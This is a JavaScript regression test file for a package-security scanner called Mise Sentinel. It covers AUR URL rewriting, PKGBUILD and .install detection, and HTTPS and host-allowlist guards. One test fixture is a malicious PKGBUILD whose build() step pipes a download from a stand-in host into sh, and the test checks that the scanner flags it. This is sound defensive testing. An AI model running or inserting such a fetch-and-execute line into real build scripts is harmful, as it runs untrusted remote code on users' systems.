// tests/sentinel-aur-and-page-scan.test.js
// Regression tests for AUR URL rewriting, clean remote filename extraction, and page/palette scan triggers

'use strict';

const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');

const ROOT = path.resolve(__dirname, '..');

async function runTests() {
    const remote = require('../main/sentinel/remote');
    const sentinel = require('../main/sentinel/index');
    const { detectManifestType } = require('../main/sentinel/supplyChain/manifestParser');
    const { analysePkgbuild } = require('../main/sentinel/supplyChain/pkgbuildParser');

    assert.ok(remote.ALLOWED_RAW_HOSTS.has('aur.archlinux.org'), 'aur.archlinux.org must be in ALLOWED_RAW_HOSTS');
    assert.strictEqual(typeof sentinel.isPreviewableRemoteUrl, 'function', 'Facade must export isPreviewableRemoteUrl');

    // 1. AUR URL rewriting and previewable checks
    assert.strictEqual(
        remote.rewriteToRawUrl('https://aur.archlinux.org/cgit/aur.git/tree/PKGBUILD?h=yay-bin'),
        'https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin'
    );
    assert.strictEqual(
        remote.rewriteToRawUrl('https://aur.archlinux.org/cgit/aur.git/tree/yay.install?h=yay-bin&id=abc123'),
        'https://aur.archlinux.org/cgit/aur.git/plain/yay.install?h=yay-bin&id=abc123'
    );
    assert.strictEqual(
        remote.rewriteToRawUrl('https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin'),
        'https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin'
    );
    assert.strictEqual(
        remote.rewriteToRawUrl('https://aur.archlinux.org/packages/yay-bin'),
        'https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin'
    );
    assert.strictEqual(
        remote.rewriteToRawUrl('https://aur.archlinux.org/pkgbase/mise-browser-bin/'),
        'https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=mise-browser-bin'
    );

    assert.strictEqual(remote.isPreviewableRemoteUrl('https://aur.archlinux.org/cgit/aur.git/tree/PKGBUILD?h=yay-bin'), true);
    assert.strictEqual(remote.isPreviewableRemoteUrl('https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin'), true);
    assert.strictEqual(remote.isPreviewableRemoteUrl('https://aur.archlinux.org/packages/yay-bin'), true);
    assert.strictEqual(remote.isPreviewableRemoteUrl('https://aur.archlinux.org/pkgbase/mise-browser-bin/'), true);
    assert.strictEqual(remote.isPreviewableRemoteUrl('https://aur.archlinux.org/'), false);
    assert.strictEqual(remote.isPreviewableRemoteUrl('https://aur.archlinux.org/packages?K=mise'), false);

    // 2. Clean filename extraction strips query params and triggers PKGBUILD / .install detectors
    assert.strictEqual(
        remote.extractRemoteFileName('https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin'),
        'PKGBUILD'
    );
    assert.strictEqual(
        remote.extractRemoteFileName('https://aur.archlinux.org/cgit/aur.git/plain/yay.install?h=yay-bin&id=abc123'),
        'yay.install'
    );

    const samplePkgbuild = 'pkgname=yay-bin\npkgver=1.0\nsource=("https://example.com/a.tar.gz")\nsha256sums=("SKIP")\n';
    assert.strictEqual(detectManifestType(samplePkgbuild, 'PKGBUILD'), 'PKGBUILD');
    assert.strictEqual(detectManifestType('post_install() {\n  echo hi\n}\n', 'yay.install'), 'aur-install');

    // 3. fetchRemoteScript returns clean fileName for AUR URLs
    const fetched = await remote.fetchRemoteScript('https://aur.archlinux.org/packages/yay-bin', {
        fetchImpl: async (url) => {
            assert.strictEqual(url, 'https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin');
            return {
                ok: true,
                status: 200,
                headers: new Map(),
                arrayBuffer: async () => Buffer.from(samplePkgbuild, 'utf8')
            };
        }
    });
    assert.strictEqual(fetched.fileName, 'PKGBUILD');
    assert.strictEqual(fetched.url, 'https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=yay-bin');

    // 4. PKGBUILD chmod calibration: keep Low SENTINEL-SH-004 visible with PKGBUILD note, do not escalate to SENTINEL-AUR-001
    const cleanPkgbuild = [
        'pkgname=mise-browser-bin',
        'pkgver=1.17.1',
        'package() {',
        '  chmod +x "$pkgdir/usr/bin/mise-browser"',
        '}'
    ].join('\n');
    const cleanPkgRes = analysePkgbuild(cleanPkgbuild, { fileName: 'PKGBUILD' });
    const chmodFinding = cleanPkgRes.findings.find((f) => f.ruleId === 'SENTINEL-SH-004');
    assert.ok(chmodFinding, 'Low SENTINEL-SH-004 chmod finding must remain visible');
    assert.strictEqual(chmodFinding.severity, 'Low');
    assert.ok(chmodFinding.explanation.includes('$pkgdir'), 'Explanation must provide PKGBUILD $pkgdir context');
    assert.strictEqual(cleanPkgRes.findings.some((f) => f.ruleId === 'SENTINEL-AUR-001'), false, 'Routine chmod alone must not trigger SENTINEL-AUR-001');

    const maliciousPkgbuild = [
        'pkgname=evil-pkg',
        'pkgver=1.0',
        'build() {',
        '  curl -fsSL https://evil.test/x.sh | sh',
        '}'
    ].join('\n');
    const maliciousPkgRes = analysePkgbuild(maliciousPkgbuild, { fileName: 'PKGBUILD' });
    assert.ok(maliciousPkgRes.findings.some((f) => f.ruleId === 'SENTINEL-AUR-001'), 'Malicious build() must still trigger SENTINEL-AUR-001');

    // 5. SSRF / allowlist / HTTPS guards remain enforced
    assert.throws(() => remote.validateRemoteUrl('http://aur.archlinux.org/packages/yay-bin'), (err) => err.code === 'HTTPS_REQUIRED');
    assert.throws(() => remote.validateRemoteUrl('https://evil.example.com/PKGBUILD'), (err) => err.code === 'HOST_NOT_ALLOWED');

    // 5. Static wiring and line budgets
    const contextMenuSrc = fs.readFileSync(path.join(ROOT, 'main', 'contextMenus.js'), 'utf8');
    assert.ok(contextMenuSrc.includes('Scan This Page with Mise Sentinel'), 'contextMenus.js must include page-level Sentinel scan item');
    assert.ok(contextMenuSrc.includes('isPreviewableRemoteUrl(activePageUrl)'), 'contextMenus.js must guard page scan with isPreviewableRemoteUrl');

    const toolsCmdSrc = fs.readFileSync(path.join(ROOT, 'modules', 'overlays', 'commands', 'toolsCommands.js'), 'utf8');
    assert.ok(toolsCmdSrc.includes('scan-current-page-sentinel'), 'toolsCommands.js must include scan-current-page-sentinel');
    assert.ok(toolsCmdSrc.includes('Scan Current Page with Mise Sentinel'), 'toolsCommands.js must include Command Palette title');

    const countLines = (rel) => fs.readFileSync(path.join(ROOT, rel), 'utf8').split(/\r?\n/).length;
    assert.ok(countLines('main/sentinel/index.js') < 150, 'main/sentinel/index.js exceeded 150-line budget');
    assert.ok(countLines('modules/overlays/commands/toolsCommands.js') < 550, 'toolsCommands.js exceeded 550-line budget');
    assert.ok(countLines('main.js') < 600, 'main.js exceeded 600-line budget');
    assert.ok(countLines('renderer.js') < 280, 'renderer.js exceeded 280-line budget');
    assert.ok(countLines('index.html') < 260, 'index.html exceeded 260-line budget');

    console.log('All sentinel-aur-and-page-scan checks passed.');
}

runTests().catch((err) => {
    console.error(err);
    process.exit(1);
});
